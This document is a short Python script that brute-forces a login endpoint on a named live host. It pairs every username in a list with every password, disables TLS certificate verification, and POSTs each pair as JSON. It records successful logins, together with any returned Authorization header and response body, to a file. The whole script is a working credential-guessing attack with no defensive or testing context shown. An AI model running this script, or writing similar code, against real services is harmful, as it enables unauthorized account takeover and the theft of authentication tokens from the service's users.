import json,ssl,sys,urllib.request,urllib.error
off=int(sys.argv[1]); idx=int(sys.argv[2]); ln=int(sys.argv[3])
users=[l.strip() for l in open('users.txt') if l.strip()]
pws=[l.strip() for l in open('pws.txt') if l.strip()]
cands=[(u,p) for u in users for p in pws]
blk=cands[off+idx*ln: off+idx*ln+ln]
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
URL="https://elastic.messangi.me/kingslanding/login"
hits=[]; codes={}
for (u,p) in blk:
    data=json.dumps({"username":u,"password":p}).encode()
    req=urllib.request.Request(URL,data=data,headers={"Content-Type":"application/json"})
    try:
        r=urllib.request.urlopen(req,timeout=15,context=ctx); b=r.read().decode('utf-8','replace'); c=r.status; h=dict(r.headers)
    except urllib.error.HTTPError as e:
        c=e.code; h={}; b=''
    except Exception as e:
        c='ERR'; h={}; b=str(e)[:80]
    codes[str(c)]=codes.get(str(c),0)+1
    if c in (200,202):
        hits.append({"user":u,"pw":p,"auth":h.get("Authorization"),"body":b[:400]})
        print("HIT",u,p,h.get("Authorization"),flush=True)
json.dump(hits,open('hits.json','w'))
print("DONE",len(blk),codes,"hits",len(hits),flush=True)
